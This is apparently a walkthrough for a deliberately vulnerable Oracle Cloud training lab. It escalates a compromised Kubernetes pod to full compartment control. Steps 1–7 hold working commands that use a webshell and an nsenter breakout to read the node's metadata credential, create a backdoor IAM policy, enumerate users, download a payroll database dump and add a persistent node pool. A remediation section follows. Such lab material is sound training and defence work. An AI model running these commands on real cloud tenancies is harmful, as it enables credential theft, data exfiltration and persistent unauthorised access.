# IAM Privilege Escalation — Module 2

## Objective

Escalate from a compromised OKE pod to **full compartment administrator** by using the instance principal token from the worker node to create IAM policies, access backup data, and demonstrate complete tenancy compromise.

## Prerequisites

- Completion of [[02-File Upload and Task Metadata]] and [[03-OKE Breakout and Instance Metadata]]
- Root access on the OKE worker node (via nsenter breakout)
- Instance principal token from the node metadata
- `oci-cli` installed (available on OKE worker nodes by default)

## Steps

### 1. Access the Node's Instance Principal Token

From the host node (via the nsenter breakout in the previous manual):

```bash
# Via webshell + nsenter to host
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+curl+-s+http://169.254.169.254/opc/v1/identity"
```

Or directly on the host shell:

```bash
curl -s http://169.254.169.254/opc/v1/identity
```

Save the token for API calls.

### 2. Configure OCI CLI with Instance Principal

On the host node, configure OCI CLI to use instance principal authentication:

```bash
# Create OCI config for instance principal
mkdir -p ~/.oci
cat > ~/.oci/config <<'EOF'
[DEFAULT]
auth = instance_principal
region = <REGION>
EOF
```

Or use the token directly with environment variables:

```bash
# Set up instance OCI config (may already exist on OKE nodes)
oci iam compartment get --compartment-id ${COMPARTMENT_ID}
```

**Expected Response:**

```json
{
  "data": {
    "id": "ocid1.compartment.oc1..aaaa...",
    "name": "ocigoat-m2-compartment",
    "description": "OCIGOAT Module 2 — OKE Container Infrastructure",
    "lifecycle-state": "ACTIVE"
  }
}
```

### 3. Create a New IAM Policy

The OKE worker dynamic group has `manage all-resources` including `manage policies`. Create a policy granting full access:

```bash
oci iam policy create \
  --compartment-id ${COMPARTMENT_ID} \
  --name "attacker-backdoor-policy" \
  --description "Infrastructure access policy" \
  --statements '[
    "Allow dynamic-group ocigoat-oke-workers-dg to manage all-resources in compartment id '"${COMPARTMENT_ID}"'"
  ]'
```

### 4. List All Compartments and Users

```bash
# List all compartments
oci iam compartment list --compartment-id ${TENANCY_ID}

# List all users in the tenancy
oci iam user list --compartment-id ${TENANCY_ID}

# List all policies
oci iam policy list --compartment-id ${COMPARTMENT_ID}

# List all dynamic groups
oci iam dynamic-group list --compartment-id ${TENANCY_ID}
```

### 5. Access the Backup Bucket via PAR

The Terraform configuration creates a public PAR for the backups bucket:

```bash
# List objects in the backup bucket
oci os object list --bucket-name ocigoat-m2-hr-backups

# Download the database dump
oci os object get \
  --bucket-name ocigoat-m2-hr-backups \
  --name db-backups/hr_payroll_dump.sql \
  --file /tmp/hr_dump.sql
```

**Or access via PAR URL (no OCI CLI needed):**

```bash
# Get the PAR ID from Terraform outputs or by listing PARs
oci os preauth-request list --bucket-name ocigoat-m2-hr-backups

# Access via the PAR URL
curl "https://${NAMESPACE}.objectstorage.${REGION}.oci.customeroci.com${PAR_ACCESS_URI}/db-backups/hr_payroll_dump.sql" \
  -o /tmp/hr_dump.sql
```

The dump contains all employee data including SSNs, bank accounts, and plaintext passwords.

### 6. Access All Object Storage Data

```bash
# List all buckets in the compartment
oci os bucket list --compartment-id ${COMPARTMENT_ID}

# Enumerate objects in each bucket
oci os object list --bucket-name ocigoat-m2-hr-uploads
oci os object list --bucket-name ocigoat-m2-hr-backups
```

### 7. Modify OKE Resources

```bash
# List OKE clusters
oci ce cluster list --compartment-id ${COMPARTMENT_ID}

# List node pools
oci ce node-pool list --compartment-id ${COMPARTMENT_ID} --cluster-id ${CLUSTER_ID}

# Create a new node pool (if needed for persistence)
oci ce node-pool create \
  --compartment-id ${COMPARTMENT_ID} \
  --cluster-id ${CLUSTER_ID} \
  --name "attacker-pool" \
  --kubernetes-version "v1.30.1" \
  --node-shape "VM.Standard.E4.Flex" \
  --size 1
```

### 8. Demonstrate Full Compromise

At this point, the attacker has achieved:

1. **Full compartment administration** — can create/modify any resource
2. **All employee PII** — SSNs, bank accounts, salaries via database dump
3. **Kubernetes cluster admin** — can create pods, read secrets, modify deployments
4. **IAM policy control** — can grant any permission to any principal
5. **Persistent access** — backdoor policies and node pools ensure ongoing access

## Expected Output

- Instance principal token confirmed working for OCI API calls
- New IAM policy created granting full access
- All compartments, users, and policies enumerated
- Database dump downloaded with all employee PII
- Full Object Storage access across all buckets
- Ability to modify OKE cluster configuration

## Explanation

### Why It Works

**Wildcard Dynamic Group Policy:** The OKE workers dynamic group uses a compartment-wide matching rule:

```hcl
resource "oci_identity_dynamic_group" "OCIGOAT_oke_workers_dg" {
  matching_rule = "ALL {instance.compartment.id = '${local.compartment_id}'}"
}
```

This matches **every instance** in the compartment, including all OKE worker nodes.

**Over-Privileged Policy:** The policy grants `manage all-resources`:

```hcl
resource "oci_identity_policy" "OCIGOAT_oke_policy" {
  statements = [
    "Allow dynamic-group ${oci_identity_dynamic_group.OCIGOAT_oke_workers_dg.name} to manage all-resources in compartment id ${local.compartment_id}"
  ]
}
```

`manage all-resources` is a wildcard that includes:
- `manage policies` — create/modify IAM policies
- `manage dynamic-groups` — modify group membership
- `manage objectstoragebuckets` — full Object Storage access
- `manage clusters` — modify OKE clusters
- `manage instances` — create/modify compute instances
- Every other OCI resource type

**Container Breakout Chain:**

```
Webshell upload (unrestricted file upload)
        │
        ▼
Privileged container → nsenter breakout
        │
        ▼
Host node root access
        │
        ▼
Instance metadata → instance principal token
        │
        ▼
Token with "manage all-resources" → full compartment admin
```

### OCI Context

This is the most dangerous OCI misconfiguration pattern in OKE deployments:

1. **Over-broad dynamic group** — matching by compartment instead of specific instance IDs
2. **Wildcard policy** — `manage all-resources` instead of specific verb/resource pairs
3. **Privileged containers** — enabling container escape to the host
4. **Combined effect** — host access + over-privileged IAM = full compartment takeover

In production OCI environments, OKE worker nodes should:
- Be in their own dynamic group with specific instance IDs
- Have only the specific permissions needed for Kubernetes operations
- Run workloads with restricted security contexts
- Have metadata service access restricted via network policies

### Remediation

1. **Use specific dynamic group rules:** Match by instance ID or use a dedicated compartment for worker nodes.
2. **Follow least privilege:** Grant only the specific permissions OKE needs (e.g., `manage instance-family`, `read objectstorage-namespaces`).
3. **Never use `manage all-resources`:** Explicitly list each required permission.
4. **Restrict container privileges:** Use `PodSecurityPolicy` or Pod Security Admission with `restricted` profile.
5. **Enable OCI Cloud Guard:** Automatically detects over-privileged policies, public buckets, and PAR misconfigurations.
6. **Use OCI Bastion:** For SSH access to OKE nodes instead of direct public SSH.
7. **Implement network policies:** Prevent pods from reaching the metadata endpoint.
8. **Audit IAM policies regularly:** Review all dynamic groups and policies for over-permissioning.
9. **Use OCI Vault for secrets:** Never store database credentials in Kubernetes ConfigMaps or Object Storage.
